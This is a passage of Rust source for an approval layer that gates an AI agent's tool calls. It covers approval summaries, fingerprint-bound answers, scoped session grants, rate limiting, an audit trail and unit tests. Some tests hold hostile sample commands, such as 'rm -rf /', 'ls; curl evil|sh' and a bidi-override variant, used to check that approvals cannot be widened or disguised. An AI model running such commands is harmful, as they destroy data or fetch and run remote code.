            v.push("Stored privately by the extension as an unverified assistant note; it becomes a project rule only if you verify it in Manage Memory".to_owned());
            v
        }
        "memory_save" => {
            let mut v = vec![
                format!("Remember: {}", head_tail(s("text"), 700)),
                format!("Scope: {}", memory_scope(args)),
            ];
            for (label, key) in [("Kind", "kind"), ("Session", "session")] {
                if !s(key).is_empty() {
                    v.push(format!("{label}: {}", s(key)));
                }
            }
            v.extend(tags_line(args));
            v.push("Stored privately by the extension, marked as an unverified assistant claim".to_owned());
            v
        }
        "memory_update" => vec![
            format!("Change memory {}", s("id")),
            format!(
                "New text: {}",
                if s("text").is_empty() {
                    "(unchanged)".to_owned()
                } else {
                    head_tail(s("text"), 700)
                }
            ),
        ],
        "memory_delete" => vec![format!("Delete memory {}", s("id"))],
        "plan_delete" => vec![
            format!("Delete work plan {}", s("planId")),
            "Removes every revision, the ledger, comments and progress of the plan from the private plan store.".to_owned(),
        ],
        "subagent_start" => {
            let scopes = args
                .get("scopes")
                .and_then(Value::as_array)
                .map(|a| a.iter().filter_map(Value::as_str).collect::<Vec<_>>().join(", "))
                .filter(|s| !s.is_empty())
                .unwrap_or_else(|| "read".to_owned());
            // One item per line: "Label: value" is a row, "Label:\nbody" a block, anything else a paragraph.
            let mut lines = vec![
                "Start a subagent. It works on the task without a person at the keyboard.".to_owned(),
                format!("Tool scopes: {scopes}"),
                "Execute and network scopes give it the rights of the client that starts it for those tools (commands, processes, tests, web access).".to_owned(),
                format!("Task:\n{}", s("task")),
            ];
            if !s("title").is_empty() {
                lines.insert(1, format!("Title: {}", s("title")));
            }
            // `review` already refused an unparsable policy; a missing one is shown as such.
            lines.push(match crate::subagent::authority::parse_policy(args) {
                Ok(Some(p)) => format!(
                    "Restrictions enforced by CodeMCP on every call it makes:\n{}",
                    p.summary()
                ),
                _ => "Restrictions: none beyond the scopes above".to_owned(),
            });
            lines.extend(subagents.review_lines(args).unwrap_or_else(|| {
                vec!["REFUSED: no model can take this task; nothing is started.".to_owned()]
            }));
            lines
        }
        "browser_open" => {
            let u = if s("url").is_empty() {
                "(blank page)"
            } else {
                s("url")
            };
            let mut lines = vec![
                // The whole URL (review() already refuses one over 2048 characters): a clipped URL would hide the
                // approval-critical suffix (path, query, userinfo tricks).
                format!("Open in a browser session: {u}"),
            ];
            if s("profileId").is_empty() {
                lines.push("The page runs in its own throw-away browser profile. Its content is untrusted and is returned to the MCP client.".to_owned());
            } else {
                lines.push(format!("It uses the saved browser profile {}: its cookies and sign-ins are available to the page and to everything this session does.", s("profileId")));
            }
            match args.get("headless").and_then(Value::as_bool) {
                Some(false) => lines.push("A browser window will open on this computer.".to_owned()),
                Some(true) => lines.push("The browser runs without a window.".to_owned()),
                None => {}
            }
            if args.get("mainWorld").and_then(Value::as_bool) == Some(true) {
                lines.push("Scripts of this session may run in the page's own JavaScript world, where the page can observe and tamper with them.".to_owned());
            }
            lines
        }
        "browser_navigate" => {
            let u = if s("url").is_empty() {
                crate::browser_tools::expand_macro(s("macro"), s("query")).unwrap_or_default()
            } else {
                s("url").to_owned()
            };
            vec![
                format!("Navigate browser session {}{} to: {u}", s("sessionId"), args.get("tabId").and_then(Value::as_str).map_or(String::new(), |t| format!(" tab {t}"))),
                "The page's content is untrusted and is returned to the MCP client.".to_owned(),
            ]
        }
        "experiment_prepare" => vec![
            format!("Prepare experiment {}: run `{}` repeatedly and read the metric {}", s("name"), s("command"), args.get("metric").map(|m| m["name"].to_string()).unwrap_or_default()),
            format!("Shell: {}", shell_label(args)),
            format!("It will run in an isolated copy of the workspace; permitted patch paths: {}", args.get("permittedPaths").map(Value::to_string).unwrap_or_else(|| "any non-credential path".to_owned())),
            "Preparing creates the copy only; every measured run is asked about separately.".to_owned(),
        ],
        "experiment_run" => vec![
            format!("Run label {} of experiment {}: executes the command approved for the experiment in its isolated copy", s("label"), s("experimentId")),
            if s("patch").is_empty() { "No patch: the baseline is measured.".to_owned() } else { format!("The candidate patch is applied to the copy first and the patched code runs:\n{}", s("patch")) },
        ],
        "rename_path" => vec![
            format!("From: {}", s("from")),
            format!("To: {}", s("to")),
            format!("Workspace root index: {root}"),
        ],
        t if t.starts_with("browser_") => crate::browser_tools::summary(t, args)
            .unwrap_or_else(|| vec![format!("Tool: {t}")]),
        _ => vec![format!("Tool: {tool}")],
    }
}

/// What the user decided.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Decision {
    /// Run this one call.
    AllowOnce,
    /// Run this call and equivalent ones until the workspace generation changes.
    AllowSession,
    /// Do not run.
    Deny,
}

/// Parses the window's answer and checks that it answers exactly the prompt that was asked.
pub fn parse_answer(
    answer: &Value,
    approval_id: &str,
    fingerprint: &str,
) -> Result<Decision, ProtocolError> {
    let bad = |m: &str| ProtocolError::new(ErrorCode::ApprovalDenied, m);
    if answer.get("approvalId").and_then(Value::as_str) != Some(approval_id)
        || answer.get("fingerprint").and_then(Value::as_str) != Some(fingerprint)
    {
        return Err(bad("the approval answer does not match the request"));
    }
    match answer.get("decision").and_then(Value::as_str) {
        Some("allowOnce") => Ok(Decision::AllowOnce),
        Some("allowSession") => Ok(Decision::AllowSession),
        Some("deny") => Ok(Decision::Deny),
        _ => Err(bad("the approval answer is malformed")),
    }
}

/// Session grants. A grant covers the same principal, tool, workspace identity, generation, agent attempt and execution
/// workspace (a recovered attempt starts without grants); for command execution it
/// also covers only the exact same arguments (no standing shell permission).
#[derive(Default)]
pub struct Grants {
    map: Mutex<HashMap<String, Grant>>,
    /// Counts the times grants were ended. A prompt remembers the value it started under; an answer that arrives
    /// after the permission mode changed or a client lost its access carries an older value and records nothing.
    epoch: std::sync::atomic::AtomicU64,
}

struct Grant {
    at: Instant,
    caller: String,
    transport: String,
}

impl Grants {
    fn key(env: &ExecutionEnvelope) -> String {
        let scope = grant_scope(&env.tool, &env.args);
        // A grant follows the folder, not its index: after a reorder it covers the same folder or nothing.
        format!(
            "{}|{}|{}|{}|{}|{}|{}|{}|{}|{}",
            env.caller_id,
            env.tool,
            env.workspace_identity,
            env.activation_generation,
            scope,
            env.agent_id.as_deref().unwrap_or(""),
            env.attempt_generation
                .map_or(String::new(), |g| g.to_string()),
            env.execution_workspace_id.as_deref().unwrap_or(""),
            crate::roots::selected_id(env).unwrap_or(""),
            // A grant for the workspace store covers no folder's own store, and the other way round.
            env.args
                .get("project")
                .and_then(Value::as_str)
                .unwrap_or("")
        )
    }

    /// True when a live grant covers `env`.
    pub fn covers(&self, env: &ExecutionEnvelope) -> bool {
        // A grant's scope can be wider than one call; a call no grant is offered for is asked about whatever was granted.
        if grant_label(&env.tool, &env.args).is_none() {
            return false;
        }
        let mut m = self
            .map
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        m.retain(|_, g| g.at.elapsed() < GRANT_TTL);
        m.contains_key(&Self::key(env))
    }

    /// Records a session grant.
    #[cfg(test)]
    fn grant(&self, env: &ExecutionEnvelope) {
        self.grant_at(env, "", self.epoch());
    }

    /// The value to pass to `grant_at` for a prompt that starts now.
    pub fn epoch(&self) -> u64 {
        self.epoch.load(std::sync::atomic::Ordering::SeqCst)
    }

    /// Records a session grant decided under `epoch`; ignored when grants were ended since (a prompt answered after
    /// the permission mode changed). Returns whether it was recorded. `transport` is how the caller came in.
    pub fn grant_at(&self, env: &ExecutionEnvelope, transport: &str, epoch: u64) -> bool {
        let mut m = self
            .map
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        if self.epoch() != epoch {
            return false;
        }
        m.insert(
            Self::key(env),
            Grant {
                at: Instant::now(),
                caller: env.caller_id.clone(),
                transport: transport.to_owned(),
            },
        );
        true
    }

    /// Ends the grants of callers whose access ended.
    pub(crate) fn forget(&self, who: &crate::calls::Worker) {
        let mut m = self
            .map
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        self.epoch.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        m.retain(|_, g| !who.owns(&g.caller, &g.transport, None));
    }

    /// Ends every grant (the permission mode changed, so earlier decisions no longer apply).
    pub fn clear(&self) {
        let mut m = self
            .map
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        self.epoch.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        m.clear();
    }

    /// Number of live grants.
    pub fn len(&self) -> usize {
        self.map
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .len()
    }

    /// True when there are none.
    pub fn is_empty(&self) -> bool {
        self.len() == 0
    }
}

/// Token bucket per principal and class (reads are cheap, effectful calls are not).
#[derive(Default)]
pub struct RateLimiter {
    buckets: Mutex<HashMap<String, (f64, Instant)>>,
}

impl RateLimiter {
    /// Takes one token or reports the limit.
    pub fn check(&self, principal: &str, category: Category) -> Result<(), ProtocolError> {
        let (burst, per_sec) = if category == Category::Read {
            (60.0, 30.0)
        } else {
            (10.0, 2.0)
        };
        let key = format!("{principal}|{}", category == Category::Read);
        let mut b = self
            .buckets
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        if b.len() > 4096 {
            b.retain(|_, (_, t)| t.elapsed() < Duration::from_secs(300));
        }
        let now = Instant::now();
        let e = b.entry(key).or_insert((burst, now));
        e.0 = (e.0 + now.duration_since(e.1).as_secs_f64() * per_sec).min(burst);
        e.1 = now;
        if e.0 >= 1.0 {
            e.0 -= 1.0;
            Ok(())
        } else {
            Err(ProtocolError::new(
                ErrorCode::RateLimited,
                "too many requests; slow down",
            ))
        }
    }
}

/// One audit record: metadata only, never arguments, file contents or command output.
#[derive(Debug, Clone)]
pub struct AuditEvent {
    /// Monotonic sequence number.
    pub seq: u64,
    /// Milliseconds since the Unix epoch (display only).
    pub at_unix_ms: u64,
    /// Tool name.
    pub tool: String,
    /// Privilege category.
    pub category: &'static str,
    /// Authenticated principal.
    pub principal: String,
    /// Operation id.
    pub operation_id: String,
    /// Activation generation.
    pub generation: u64,
    /// `none`, `grant`, `once`, `session`, `auto`, `denied`, `timeout`.
    pub approval: &'static str,
    /// Permission mode in force when the call asked for approval (empty when no approval step applied).
    pub mode: &'static str,
    /// `ok` or the error code.
    pub outcome: String,
    /// Wall time of the call.
    pub duration_ms: u64,
    /// First bytes of the argument hash, to correlate retries without storing arguments.
    pub args_fingerprint: String,
    /// Managed agent the call was made by (a claimed child session), when it was one.
    pub agent_id: Option<String>,
    /// Attempt of that managed agent.
    pub attempt: Option<u64>,
    /// The `execute` operation whose code made this call through the capability bridge.
    pub parent_operation_id: Option<String>,
}

/// Bounded in-memory audit trail.
#[derive(Default)]
pub struct Audit {
    events: Mutex<VecDeque<AuditEvent>>,
    seq: std::sync::atomic::AtomicU64,
}

impl Audit {
    const CAP: usize = 1000;

    /// Counts over the retained events: `{total, errors, byOutcome}` (the trail keeps the most recent 1000).
    pub fn metrics(&self) -> Value {
        let q = self
            .events
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let mut by: std::collections::BTreeMap<&str, u64> = std::collections::BTreeMap::new();
        for e in q.iter() {
            *by.entry(e.outcome.as_str()).or_default() += 1;
        }
        let errors: u64 = by
            .iter()
            .filter(|(k, _)| **k != "ok")
            .map(|(_, v)| *v)
            .sum();
        json!({"total": q.len(), "errors": errors, "byOutcome": by})
    }

    /// Appends an event.
    pub fn record(&self, mut e: AuditEvent) {
        e.seq = self.seq.fetch_add(1, std::sync::atomic::Ordering::Relaxed) + 1;
        e.args_fingerprint = e.args_fingerprint.chars().take(16).collect();
        let mut q = self
            .events
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        if q.len() == Self::CAP {
            q.pop_front();
        }
        q.push_back(e);
    }

    /// Most recent events first.
    pub fn list(&self, limit: usize) -> Value {
        let q = self
            .events
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner);
        let events: Vec<Value> = q
            .iter()
            .rev()
            .take(limit)
            .map(|e| json!({"seq": e.seq, "atUnixMs": e.at_unix_ms, "tool": e.tool, "category": e.category, "principal": e.principal, "operationId": e.operation_id, "generation": e.generation, "approval": e.approval, "mode": e.mode, "outcome": e.outcome, "durationMs": e.duration_ms, "argsFingerprint": e.args_fingerprint, "agentId": e.agent_id, "attempt": e.attempt, "parentOperationId": e.parent_operation_id}))
            .collect();
        json!({"events": events})
    }
}

/// Argument fingerprint for audit correlation.
pub fn audit_args_fingerprint(args: &Value) -> String {
    let mut digest = args_digest(args);
    digest.truncate(16);
    digest
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Stands in for the service: the lines about where a task goes, or no route.
    struct Routed(Option<&'static str>);

    impl SubagentReview for Routed {
        fn review_lines(&self, _args: &Value) -> Option<Vec<String>> {
            self.0.map(|l| vec![l.to_owned()])
        }
    }

    /// Only `subagent_start` is described by the service.
    fn review(tool: &str, args: &Value) -> Result<(), String> {
        super::review(tool, args, &Routed(None))
    }

    /// See [`review`].
    fn summary(tool: &str, args: &Value) -> Vec<String> {
        super::summary(tool, args, &Routed(None))
    }

    #[test]
    fn a_subagent_is_shown_with_its_whole_task_scopes_and_destination() {
        let to = Routed(Some("Runs on a model API: sent to api.example.com."));
        let task = "Refactor the parser.\nThen run the tests.";
        let args = json!({"task": task, "title": "Parser", "scopes": ["read", "execute"], "policy": {"tools": {"deny": ["write_file"]}}});
        super::review("subagent_start", &args, &to).unwrap();
        let shown = super::summary("subagent_start", &args, &to).join("\n");
        for needle in [
            task,
            "Title: Parser",
            "Tool scopes: read, execute",
            "api.example.com",
            "write_file",
        ] {
            assert!(shown.contains(needle), "{needle}: {shown}");
        }
        let plain = super::summary("subagent_start", &json!({"task": "x"}), &to).join("\n");
        assert!(plain.contains("Tool scopes: read\n"), "{plain}");
        // Every start is its own decision.
        assert!(grant_label("subagent_start", &args).is_none());
    }

    #[test]
    fn a_subagent_that_cannot_be_shown_completely_is_refused() {
        let to = Routed(Some("somewhere"));
        let task = |t: &str| json!({"task": t});
        assert!(super::review("subagent_start", &task(&"p".repeat(4000)), &to).is_ok());
        let err = super::review("subagent_start", &task(&"p".repeat(4001)), &to).unwrap_err();
        assert!(err.contains("4000"), "{err}");
        assert!(super::review("subagent_start", &task("ok\u{202E}evil"), &to).is_err());
        let policy = json!({"task": "x", "policy": {"paths": {"read": ["../etc"]}}});
        assert!(super::review("subagent_start", &policy, &to).is_err());
        assert!(review("subagent_start", &task("x")).is_err(), "no route");
        let shown = summary("subagent_start", &task("x")).join(" ");
        assert!(shown.contains("REFUSED"), "{shown}");
    }

    fn env(tool: &str, cat: Category, args: Value, generation: u64) -> ExecutionEnvelope {
        ExecutionEnvelope {
            request_id: "r".into(),
            operation_id: "op-1".into(),
            caller_id: "alice".into(),
            window_instance_id: "w".into(),
            workspace_identity: "ws1".into(),
            activation_generation: generation,
            task_id: None,
            tool: tool.into(),
            category: cat,
            args,
            deadline_unix_ms: 1,
            cancellation_id: None,
            agent_id: None,
            attempt_generation: None,
            execution_workspace_id: None,
            source_revision: None,
            intent: None,
            idempotency_key: None,
            parent_operation_id: None,
            path_policy: None,
            context_filter: None,
            roots: None,
        }
    }

    #[test]
    fn fingerprint_binds_every_dimension() {
        let base = env(
            "run_command",
            Category::Execute,
            json!({"command": "ls"}),
            3,
        );
        let f = fingerprint(&base);
        assert_eq!(f, fingerprint(&base.clone()));
        let mut changed = base.clone();
        changed.args = json!({"command": "rm -rf /"});
        assert_ne!(f, fingerprint(&changed), "changed command");
        let mut next_gen = base.clone();
        next_gen.activation_generation = 4;
        assert_ne!(f, fingerprint(&next_gen), "different generation");
        let mut ws = base.clone();
        ws.workspace_identity = "ws2".into();
        assert_ne!(f, fingerprint(&ws), "different workspace");
        let mut who = base.clone();
        who.caller_id = "mallory".into();
        assert_ne!(f, fingerprint(&who), "different principal");
        let mut op = base.clone();
        op.operation_id = "op-2".into();
        assert_ne!(f, fingerprint(&op), "different operation");
        // key order of the arguments must not matter
        let a = env("t", Category::Write, json!({"a": 1, "b": 2}), 1);
        let b = env(
            "t",
            Category::Write,
            serde_json::from_str(r#"{"b":2,"a":1}"#).unwrap(),
            1,
        );
        assert_eq!(fingerprint(&a), fingerprint(&b));
    }

    #[test]
    fn the_shell_engine_is_part_of_what_is_approved_and_shown() {
        let native = env(
            "run_command",
            Category::Execute,
            json!({"command": "ls", "shell": "native"}),
            3,
        );
        let mut embedded = native.clone();
        embedded.args = json!({"command": "ls", "shell": "embedded"});
        assert_ne!(
            fingerprint(&native),
            fingerprint(&embedded),
            "an approval for the platform shell must not cover the embedded engine"
        );
        let lines = summary("run_command", &embedded.args).join("\n");
        assert!(lines.contains("Shell: embedded bash engine"), "{lines}");
        let lines = summary("run_command", &native.args).join("\n");
        assert!(lines.contains("Shell: platform shell"), "{lines}");
        for args in [
            json!({"command": "ls", "shell": "auto"}),
            json!({"command": "ls"}),
        ] {
            let auto = summary("run_command", &args).join("\n");
            assert!(
                auto.contains("Shell: embedded bash engine"),
                "auto and the default prefer the bundled engine before approval: {auto}"
            );
        }
        assert_ne!(
            fingerprint(&native),
            {
                let mut auto = native.clone();
                auto.args = json!({"command": "ls", "shell": "auto"});
                fingerprint(&auto)
            },
            "an approval for the platform shell must not cover auto"
        );
    }

    #[test]
    fn an_experiment_is_shown_with_its_shell_its_folder_and_its_isolated_copy() {
        let args =
            json!({"name": "n", "command": "cargo bench", "metric": {"name": "ms"}, "root": 1});
        let lines = summary("experiment_prepare", &args).join("\n");
        assert!(lines.contains("Shell: embedded bash engine"), "{lines}");
        let p = approval_preview("experiment_prepare", &args).unwrap();
        assert!(
            p["shell"]
                .as_str()
                .unwrap()
                .starts_with("embedded bash engine"),
            "the editor reads this prefix: {p}"
        );
        assert_eq!(
            (p["root"].as_u64(), p["isolated"].as_bool()),
            (Some(1), Some(true))
        );
        assert!(p.get("cwd").is_none(), "{p}");
    }

    #[test]
    fn every_file_tool_warns_about_locations_that_run_code() {
        let calls = |path: &str| {
            [
                ("write_file", json!({"path": path, "content": "x"})),
                (
                    "edit_file",
                    json!({"path": path, "edits": [{"oldText": "a", "newText": "b"}]}),
                ),
                (
                    "edit_lines",
                    json!({"path": path, "edits": [{"op": "insertAfter", "at": "1#0000", "lines": ["x"]}]}),
                ),
                ("delete_path", json!({"path": path, "recursive": true})),
                ("rename_path", json!({"from": "a", "to": path})),
                ("rename_path", json!({"from": path, "to": "a"})),
            ]
        };
        let warns = |tool: &str, args: &Value| {
            summary(tool, args)
                .iter()
                .filter(|l| l.starts_with("WARNING: this location"))
                .count()
        };
        for path in [
            ".git/hooks/pre-commit",
            ".vscode/tasks.json",
            "pkg/package.json",
            ".husky",
            "sub\\.vscode",
        ] {
            for (tool, args) in calls(path) {
                assert_eq!(warns(tool, &args), 1, "{tool} {args}");
                assert!(grant_label(tool, &args).is_none(), "{tool} {args}");
            }
        }
        for (tool, args) in calls("src/main.rs") {
            assert_eq!(warns(tool, &args), 0, "{tool} {args}");
            assert!(grant_label(tool, &args).is_some(), "{tool} {args}");
        }
    }

    #[test]
    fn answers_must_echo_the_exact_prompt() {
        let ok = json!({"approvalId": "a1", "fingerprint": "ff", "decision": "allowOnce"});
        assert_eq!(parse_answer(&ok, "a1", "ff").unwrap(), Decision::AllowOnce);
        assert!(parse_answer(&ok, "a2", "ff").is_err(), "other prompt");
        assert!(
            parse_answer(&ok, "a1", "00").is_err(),
            "changed command (fingerprint)"
        );
        assert!(
            parse_answer(
                &json!({"approvalId": "a1", "fingerprint": "ff", "decision": "yes"}),
                "a1",
                "ff"
            )
            .is_err()
        );
        assert!(parse_answer(&json!({}), "a1", "ff").is_err());
        assert_eq!(
            parse_answer(
                &json!({"approvalId": "a1", "fingerprint": "ff", "decision": "deny"}),
                "a1",
                "ff"
            )
            .unwrap(),
            Decision::Deny
        );
    }

    #[test]
    fn a_memory_grant_never_crosses_between_stores() {
        let g = Grants::default();
        let save = |project: Option<&str>| {
            let mut args = json!({"text": "x"});
            if let Some(p) = project {
                args["project"] = json!(p);
            }
            env("memory_save", Category::Write, args, 1)
        };
        g.grant(&save(None));
        assert!(!g.covers(&save(Some("r1:a"))));
        g.grant(&save(Some("r1:a")));
        assert!(!g.covers(&save(Some("r1:b"))));
    }

    #[test]
    fn a_memory_grant_covers_only_the_scope_and_kind_that_were_shown() {
        for (tool, text) in [("memory_save", "text"), ("learn", "memory")] {
            let g = Grants::default();
            let note = |scope: Option<&str>, words: &str| {
                let mut args = json!({});
                args[text] = json!(words);
                if let Some(s) = scope {
                    args["scope"] = json!(s);
                }
                env(tool, Category::Write, args, 1)
            };
            g.grant(&note(None, "one"));
            assert!(
                g.covers(&note(Some("workspace"), "two")),
                "{tool}: the same scope, named or not"
            );
            assert!(
                !g.covers(&note(Some("user"), "one")),
                "{tool}: every project"
            );
        }
        let g = Grants::default();
        let kind = |k: &str| {
            env(
                "memory_save",
                Category::Write,
                json!({"text": "x", "kind": k}),
                1,
            )
        };
        g.grant(&kind("fact"));
        assert!(g.covers(&kind("fact")));
        assert!(!g.covers(&kind("instruction")));
        let update = |id: &str| {
            env(
                "memory_update",
                Category::Write,
                json!({"id": id, "text": "x"}),
                1,
            )
        };
        g.grant(&update("m1"));
        assert!(g.covers(&update("m1")) && !g.covers(&update("m2")));
        for tool in ["memory_delete", "plan_delete"] {
            assert!(grant_label(tool, &json!({})).is_none(), "{tool}");
        }
        let shown = summary(
            "memory_save",
            &json!({"text": "x", "kind": "instruction", "tags": ["a", "b"]}),
        );
        assert!(shown.contains(&"Kind: instruction".to_owned()), "{shown:?}");
        assert!(shown.contains(&"Tags: a, b".to_owned()), "{shown:?}");
        let shown = summary("learn", &json!({"memory": "x", "context": "why"}));
        assert!(shown.contains(&"Context: why".to_owned()), "{shown:?}");
    }

    #[test]
    fn session_grants_are_scoped_and_shell_grants_are_exact() {
        let g = Grants::default();
        let e1 = env("edit_file", Category::Write, json!({"path": "a"}), 1);
        g.grant(&e1);
        assert!(
            g.covers(&env(
                "edit_file",
                Category::Write,
                json!({"path": "a", "edits": []}),
                1
            )),
            "writes: the same path, whatever the edits, in this workspace and generation"
        );
        assert!(
            !g.covers(&env("edit_file", Category::Write, json!({"path": "b"}), 1)),
            "a grant for one path never covers another"
        );
        assert!(
            !g.covers(&env("edit_file", Category::Write, json!({"path": "a"}), 2)),
            "new generation ends the grant"
        );
        assert!(
            !g.covers(&env("write_file", Category::Write, json!({"path": "a"}), 1)),
            "other tool"
        );
        let mut other = e1.clone();
        other.caller_id = "bob".into();
        assert!(!g.covers(&other), "other principal");
        let c = env(
            "run_command",
            Category::Execute,
            json!({"command": "ls"}),
            1,
        );
        g.grant(&c);
        assert!(g.covers(&env(
            "run_command",
            Category::Execute,
            json!({"command": "ls"}),
            1
        )));
        assert!(
            !g.covers(&env(
                "run_command",
                Category::Execute,
                json!({"command": "ls; curl evil|sh"}),
                1
            )),
            "a shell grant never covers a different command"
        );
    }

    #[test]
    fn a_grant_to_delete_one_path_never_covers_deleting_its_tree() {
        let delete = |args: Value| env("delete_path", Category::Write, args, 1);
        let plain = delete(json!({"path": "build"}));
        let explicit = delete(json!({"path": "build", "recursive": false}));
        let tree = delete(json!({"path": "build", "recursive": true}));
        let g = Grants::default();
        g.grant(&plain);
        assert!(g.covers(&plain) && g.covers(&explicit));
        assert!(!g.covers(&tree));
        let g = Grants::default();
        g.grant(&tree);
        assert!(g.covers(&tree) && !g.covers(&plain));
        assert_ne!(
            grant_label("delete_path", &plain.args),
            grant_label("delete_path", &tree.args),
            "the offer says that everything inside is included"
        );
    }

    #[test]
    fn a_grant_compares_the_whole_digest_and_the_audit_keeps_a_short_one() {
        let hex = |s: &str, n: usize| s.len() == n && s.bytes().all(|b| b.is_ascii_hexdigit());
        for (tool, args) in [
            ("run_command", json!({"command": "ls"})),
            ("execute", json!({"language": "py", "code": "1"})),
            ("write_file", json!({"path": "a"})),
            ("delete_path", json!({"path": "a"})),
            ("rename_path", json!({"from": "a", "to": "b"})),
            ("debug_control", json!({"sessionId": "d"})),
            ("browser_click", json!({"sessionId": "s"})),
            ("browser_open", json!({"url": "https://a.example/"})),
            ("browser_navigate", json!({"url": "https://a.example/"})),
        ] {
            assert!(hex(&grant_scope(tool, &args), 64), "{tool}");
        }
        let args = json!({"command": "ls"});
        assert!(hex(&audit_args_fingerprint(&args), 16));
        assert!(args_digest(&args).starts_with(&audit_args_fingerprint(&args)));
    }

    #[test]
    fn rate_limiter_allows_bursts_then_refuses() {
        let r = RateLimiter::default();
        let ok = (0..10)
            .filter(|_| r.check("p", Category::Write).is_ok())
            .count();
        assert_eq!(ok, 10);
        assert_eq!(
            r.check("p", Category::Write).unwrap_err().code,
            ErrorCode::RateLimited
        );
        assert!(r.check("q", Category::Write).is_ok(), "per principal");
        assert!(
            r.check("p", Category::Read).is_ok(),
            "reads have their own bucket"
        );
    }

    #[test]
    fn summaries_show_the_exact_command_and_paths() {
        let s = summary("run_command", &json!({"command": "npm test", "cwd": "pkg"}));
        assert!(s[0].contains("npm test") && s[1].contains("pkg"));
        // A call that continues a session runs wherever the session is, unless it names a directory or starts it afresh.
        let directory = |args: Value| {
            let shown = approval_preview("run_command", &args).unwrap();
            (
                summary("run_command", &args)[1].clone(),
                shown["inSession"] == true,
            )
        };
        let (line, in_session) = directory(json!({"command": "rm -r out", "session": "main"}));
        assert!(
            line.contains("session's current directory") && in_session,
            "{line}"
        );
        for (args, dir) in [
            (
                json!({"command": "ls", "session": "main", "cwd": "pkg"}),
                "Directory: pkg",
            ),
            (
                json!({"command": "ls", "session": "main", "resetSession": true}),
                "Directory: (workspace root)",
            ),
            (json!({"command": "ls"}), "Directory: (workspace root)"),
        ] {
            assert_eq!(directory(args), (dir.to_owned(), false));
        }
        let s = summary("rename_path", &json!({"from": "a.txt", "to": "b.txt"}));
        assert_eq!(s[0], "From: a.txt");
        assert!(
            summary(
                "edit_file",
                &json!({"path": "x", "edits": [{"oldText": "a", "newText": "b"}]})
            )
            .iter()
            .any(|l| l.contains("replace"))
        );
    }

    #[test]
    fn audit_keeps_metadata_only_and_is_bounded() {
        let a = Audit::default();
        for i in 0..1200 {
            a.record(AuditEvent {
                seq: 0,
                at_unix_ms: i,
                tool: "t".into(),
                category: "write",
                principal: "p".into(),
                operation_id: format!("o{i}"),
                generation: 1,
                approval: "once",
                mode: "ask",
                outcome: "ok".into(),
                duration_ms: 1,
                args_fingerprint: audit_args_fingerprint(&json!({"secret": "x"})),
                agent_id: None,
                attempt: None,
                parent_operation_id: None,
            });
        }
        let l = a.list(5000);
        assert_eq!(l["events"].as_array().unwrap().len(), 1000);
        assert_eq!(l["events"][0]["seq"], 1200);
        assert!(!l.to_string().contains("secret"));
    }

    #[test]
    fn grants_cannot_be_widened_by_changing_what_matters() {
        let g = Grants::default();
        let site = env(
            "browser_navigate",
            Category::Network,
            json!({"sessionId": "s", "url": "https://docs.example.com/a?x=1"}),
            1,
        );
        g.grant(&site);
        assert!(g.covers(&env(
            "browser_navigate",
            Category::Network,
            json!({"sessionId": "s", "url": "HTTPS://docs.example.com/other"}),
            1
        )));
        assert!(
            !g.covers(&env(
                "browser_navigate",
                Category::Network,
                json!({"sessionId": "s", "url": "https://evil.example.net/"}),
                1
            )),
            "another origin"
        );
        assert!(
            !g.covers(&env(
                "browser_navigate",
                Category::Network,
                json!({"sessionId": "s", "url": "http://docs.example.com/"}),
                1
            )),
            "another scheme"
        );
    }

    #[test]
    fn some_calls_only_ever_get_allow_once() {
        assert!(
            grant_label("browser_type", &json!({})).is_none(),
            "typed text is always reviewed"
        );
        for p in [
            ".git/hooks/pre-commit",
            ".vscode/tasks.json",
            "pkg/package.json",
            ".github/workflows/ci.yml",
            "a\\.husky\\pre-push",
        ] {
            assert!(
                grant_label("write_file", &json!({"path": p})).is_none(),
                "{p}"
            );
            assert!(
                grant_label("edit_file", &json!({"path": p})).is_none(),
                "{p}"
            );
        }
        assert!(
            grant_label(
                "rename_path",
                &json!({"from": "a.txt", "to": ".git/hooks/x"})
            )
            .is_none()
        );
        assert!(grant_label("write_file", &json!({"path": "src/main.rs"})).is_some());
        assert!(
            grant_label("run_command", &json!({}))
                .unwrap()
                .contains("exact command")
        );
    }

    #[test]
    fn calls_that_cannot_be_shown_completely_are_refused_not_clipped() {
        let long = "x".repeat(1501);
        assert!(review("run_command", &json!({"command": long})).is_err());
        assert!(
            review(
                "run_command",
                &json!({"command": "ls ".to_owned() + &"\n".repeat(40)})
            )
            .is_err(),
            "newline padding"
        );
        assert!(
            review("run_command", &json!({"command": "ls\u{202E}; curl evil"})).is_err(),
            "bidi override"
        );
        assert!(
            review("run_command", &json!({"command": "echo \u{1b}[2J hidden"})).is_err(),
            "control characters"
        );
        assert!(review("run_command", &json!({"command": "ls -la && echo done"})).is_ok());
        assert!(review("browser_type", &json!({"text": "y".repeat(301)})).is_err());
        let edits: Vec<_> = (0..11)
            .map(|_| json!({"oldText": "a", "newText": "b"}))
            .collect();
        assert!(
            review("edit_file", &json!({"path": "a", "edits": edits})).is_err(),
            "too many edits to review"
        );
        assert!(
            review(
                "edit_file",
                &json!({"path": "a", "edits": [{"oldText": "a".repeat(401), "newText": "b"}]})
            )
            .is_err()
        );
        // what is shown carries no invisible characters, and omissions are stated
        let shown = summary("run_command", &json!({"command": "a\u{200B}b"}));
        assert!(shown[0].contains("⟦U+200B⟧"));
        let w = summary(
            "write_file",
            &json!({"path": ".git/hooks/pre-commit", "content": "c".repeat(2000)}),
        );
        assert!(
            w.iter().any(|l| l.contains("WARNING"))
                && w.iter().any(|l| l.contains("sha256"))
                && w.iter().any(|l| l.contains("characters not shown"))
        );
    }

    #[test]
    fn anchored_edits_show_every_operation_and_never_carry_a_blanket_grant() {
        let args = json!({"path": "src/a.rs", "edits": [
            {"op": "replace", "start": "12#ab12", "end": "14#cd34", "lines": ["let x = 1;"]},
